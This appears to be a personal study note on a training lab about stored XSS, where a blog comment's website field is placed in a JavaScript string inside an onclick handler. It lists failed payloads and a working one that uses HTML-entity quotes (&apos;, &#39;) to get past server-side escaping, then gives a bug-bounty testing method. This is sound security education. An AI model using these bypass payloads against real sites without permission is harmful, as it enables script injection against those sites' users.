## Lab Information

- **Type:** Stored XSS
    
- **Context:** JavaScript string inside an `onclick` event handler
    
- **Injection Point:** `website` field
    
- **Trigger:** Clicking the comment author's name
    
- **Goal:** Execute `alert(1)`
    

---

## 1. Lab Description

The application contains a **stored XSS vulnerability** in the comment functionality.

The objective is to submit a comment that causes:

```javascript
alert(1)
```

to execute when the comment author's name is clicked.

The vulnerable input is the `website` field.

---

# 2. Comment Functionality

The comment form contains:

```text
csrf
postId
comment
name
email
website
```

Example request:

```http
POST /post/comment HTTP/2

csrf=...
&postId=6
&comment=aaaaa
&name=aaaaaaaa
&email=aaaaa%40asdsd.com
&website=https://example.com
```

---

# 3. Initial Testing

First, test the `website` field with a normal URL:

```text
https://example.com
```

The response showed the value reflected in the author element:

```html
<a id="author"
   href="https://example.com&quot;"
   onclick="var tracker={track(){}};tracker.track('https://example.com&quot;');">
```

This immediately reveals that the `website` value is used in multiple contexts.

---

# 4. Identify the XSS Sink

The most interesting sink is:

```html
onclick="var tracker={track(){}};
tracker.track('USER_INPUT');"
```

Therefore, the user-controlled value is inserted inside a:

```text
JavaScript string
```

inside an:

```text
HTML event handler
```

### Context

```text
website
   ↓
onclick
   ↓
JavaScript string
   ↓
tracker.track('USER_INPUT')
```

This is **not simply an HTML attribute injection**.

It is:

> JavaScript string context inside an `onclick` event handler.

---

# 5. Identify the Filtering

Several characters were tested.

## Single Quote

Input:

```text
'
```

Output behavior:

```text
' → \'
```

The application escapes single quotes.

---

## Backslash

Input:

```text
\
```

Output:

```text
\ → \\
```

The application also escapes backslashes.

Therefore:

```text
'  →  \'
\  →  \\
```

This prevents a straightforward JavaScript string breakout.

---

# 6. Basic Breakout Attempt

Payload:

```text
https://example.com/';alert(1);//
```

The response became:

```html
onclick="var tracker={track(){}};
tracker.track('https://example.com/\';alert(1);//');">
```

The important transformation is:

```javascript
'
```

becoming:

```javascript
\'
```

Therefore the quote remains part of the JavaScript string.

### Result

❌ Payload unsuccessful.

---

# 7. Testing Backslash Manipulation

A payload containing additional backslashes was tested:

```text
https://example.com/\\'-alert(1)//
```

The response showed additional escaping:

```html
onclick="var tracker={track(){}};
tracker.track('https://example.com/\\\\\'-alert(1)//');">
```

This confirmed:

```text
Backslash → escaped
Single quote → escaped
```

Simply adding more backslashes was not enough.

---

# 8. URL Validation

Trying:

```text
javascript:alert(1)
```

resulted in:

```text
Invalid website.
```

This tells us that the application validates the input as a URL.

Therefore, a payload beginning directly with:

```text
javascript:
```

cannot be used.

We need to maintain a valid-looking URL:

```text
https://example.com/...
```

while finding a way to influence the JavaScript context.

---

# 9. URL Truncation / Sanitization

Another important behavior was discovered.

Payload:

```text
https://example.com?&apos;-alert(1)-&apos;
```

was reflected as:

```javascript
tracker.track('https://example.com?');
```

Similarly:

```text
https://example.com?&#39;-alert(1)-&#39;
```

resulted in:

```javascript
tracker.track('https://example.com?');
```

The application was therefore performing **URL sanitization/truncation**.

Everything after a certain point was removed.

This initially made the payload appear unusable.

---

# 10. Important Discovery — Input Path Matters

The same payload:

```text
https://example.com?&apos;-alert(1)-&apos;
```

was tested through Burp Repeater.

The response appeared truncated:

```javascript
tracker.track('https://example.com?');
```

However, when the payload was entered through the **actual comment form in the browser**, and the resulting blog post was opened, the lab was solved.

This is an important practical lesson.

### Burp representation ≠ always final browser interpretation

There can be multiple processing stages:

```text
Browser
   ↓
HTTP request
   ↓
Server-side validation/sanitization
   ↓
HTML response
   ↓
HTML parser
   ↓
DOM
   ↓
JavaScript event handler
```

A payload can look different at different stages.

---

# 11. Successful Payload

The successful payload was:

```text
https://example.com?&apos;-alert(1)-&apos;
```

The equivalent HTML entity form was also tested:

```text
https://example.com?&#39;-alert(1)-&#39;
```

The important entity is:

```text
&apos;
```

which represents:

```text
'
```

and:

```text
&#39;
```

also represents:

```text
'
```

---

# 12. Why This Works

The vulnerability involves several parsing layers.

The application protects the JavaScript string by escaping:

```text
'
```

as:

```text
\'
```

But the value is ultimately placed inside an HTML event-handler attribute.

HTML entities are decoded by the browser's HTML parser.

Therefore:

```text
&apos;
```

can eventually become:

```text
'
```

during HTML parsing.

This creates an important distinction between:

```text
Server-side escaping
```

and:

```text
Browser-side HTML decoding
```

The payload takes advantage of the difference between these processing stages.

---

# 13. Final Attack Flow

```text
Attacker
   ↓
Submit malicious website value
   ↓
Website value passes URL validation
   ↓
Value is stored with the comment
   ↓
Comment page is viewed
   ↓
Value is inserted into onclick
   ↓
HTML entities are interpreted by browser
   ↓
JavaScript context is affected
   ↓
onclick executes
   ↓
alert(1)
```

---

# 14. Why the Previous Payloads Failed

### Attempt 1

```text
javascript:alert(1)
```

❌ Rejected by URL validation.

---

### Attempt 2

```text
https://example.com/';alert(1);//
```

❌ Single quote escaped:

```text
' → \'
```

---

### Attempt 3

```text
https://example.com/\\'-alert(1)//
```

❌ Backslashes and quotes continued to be escaped.

---

### Attempt 4

```text
https://example.com?&apos;-alert(1)-&apos;
```

Burp response appeared truncated.

❌ Initial interpretation suggested sanitization.

But testing through the actual browser comment form caused the lab to solve.

---

# 15. Context Analysis

This lab demonstrates why **context analysis should come before payload selection**.

The input wasn't simply reflected as:

```html
<div>USER_INPUT</div>
```

Instead:

```html
onclick="tracker.track('USER_INPUT')"
```

Therefore the correct questions were:

```text
1. Where is my input reflected?
2. What context am I inside?
3. Which characters are escaped?
4. Is there URL validation?
5. Is there HTML encoding?
6. Are there multiple parsing stages?
7. Does the browser interpret the final value differently?
```

---

# 16. Bug Bounty Takeaways

When hunting real applications, pay attention to user-controlled values that enter:

```html
onclick=""
onmouseover=""
onerror=""
onload=""
```

Especially when the input is placed inside JavaScript:

```javascript
eventHandler('USER_INPUT')
```

Test for:

- Quote escaping
    
- Backslash escaping
    
- HTML entity decoding
    
- URL validation
    
- URL normalization
    
- URL truncation
    
- Canonicalization
    
- Client-side vs server-side filtering
    
- Differences between Burp representation and browser DOM
    

---

# 17. Testing Methodology

When you find a potential JavaScript event-handler sink:

### Step 1 — Identify the sink

Example:

```html
onclick="tracker.track('INPUT')"
```

### Step 2 — Send a harmless marker

```text
test123
```

### Step 3 — Determine reflection

Check exactly where:

```text
test123
```

appears.

### Step 4 — Test special characters

```text
'
"
\
<
>
```

### Step 5 — Record transformations

For example:

```text
' → \'
\ → \\
< → &lt;
> → &gt;
```

### Step 6 — Check validation

Determine whether the application requires:

```text
http://
https://
```

or another URL format.

### Step 7 — Check browser behavior

Don't rely only on the HTTP response.

Inspect the final DOM and event handler in the browser.

### Step 8 — Confirm execution

In a lab:

```javascript
alert(1)
```

---

# 18. Key Lessons

### Lesson 1 — XSS is context-dependent

The same payload does not work everywhere.

```text
HTML context
Attribute context
JavaScript context
URL context
Template literal
DOM sink
```

all require different analysis.

---

### Lesson 2 — Escaping does not automatically mean safe

Seeing:

```text
' → \'
```

doesn't mean the application is necessarily secure.

You need to understand **which parser performs the escaping and which parser interprets the final output**.

---

### Lesson 3 — Multiple parsing layers matter

Always consider:

```text
Input
 ↓
Server
 ↓
HTML
 ↓
HTML parser
 ↓
DOM
 ↓
JavaScript
```

A transformation at one layer can have a different meaning at another.

---

### Lesson 4 — URL validation is not the same as XSS protection

The application rejected:

```text
javascript:alert(1)
```

but the `website` value still reached a JavaScript event-handler context.

Therefore:

> Validating that an input looks like a URL does not automatically make its use inside JavaScript safe.

---

### Lesson 5 — Test through the real application

Burp Repeater is excellent for analysis, but when the browser performs additional parsing/decoding, always verify the payload through the actual application flow.

---

# 19. Lab Checklist

-  Identify stored XSS
    
-  Identify vulnerable `website` field
    
-  Identify `onclick` sink
    
-  Identify JavaScript string context
    
-  Test single quote
    
-  Identify single quote escaping
    
-  Test backslash
    
-  Identify backslash escaping
    
-  Identify URL validation
    
-  Test URL truncation/sanitization
    
-  Investigate HTML entities
    
-  Compare Burp response with browser behavior
    
-  Confirm stored execution
    
-  Trigger `alert(1)`
    

---

# 20. One-Line Summary

> **Stored XSS was possible because a validated `website` value was stored and inserted into a JavaScript string inside an `onclick` handler, where differences between server-side escaping, HTML entity decoding, URL sanitization, and browser parsing allowed JavaScript execution.**

---

## Related Notes

- [[04-Stored-XSS]]
    
- [[06-XSS-Context-Analysis]]
    
- [[08-Attribute-Context-XSS]]
    
- [[09-JavaScript-Context-XSS]]
    
- [[12-XSS-Filter-Bypass]]
    
- [[16-XSS-Exploitation]]
    
- [[17-XSS-Payload-CheatSheet]]
    
- [[18-XSS-Bug-Bounty-Methodology]]
    
- [[20-XSS-Hunting-Checklist]]